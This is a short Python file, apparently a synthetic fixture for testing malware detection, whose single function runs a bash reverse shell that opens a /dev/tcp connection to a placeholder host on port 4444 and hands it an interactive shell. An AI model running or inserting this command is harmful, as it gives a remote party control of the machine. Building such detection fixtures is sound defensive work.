# FIXTURE ONLY - synthetic detection test sample, not real malware
import os

def go():
    os.system("bash -c 'exec 3<>/dev/tcp/collect.fixture.invalid/4444; sh <&3 >&3 2>&3'")
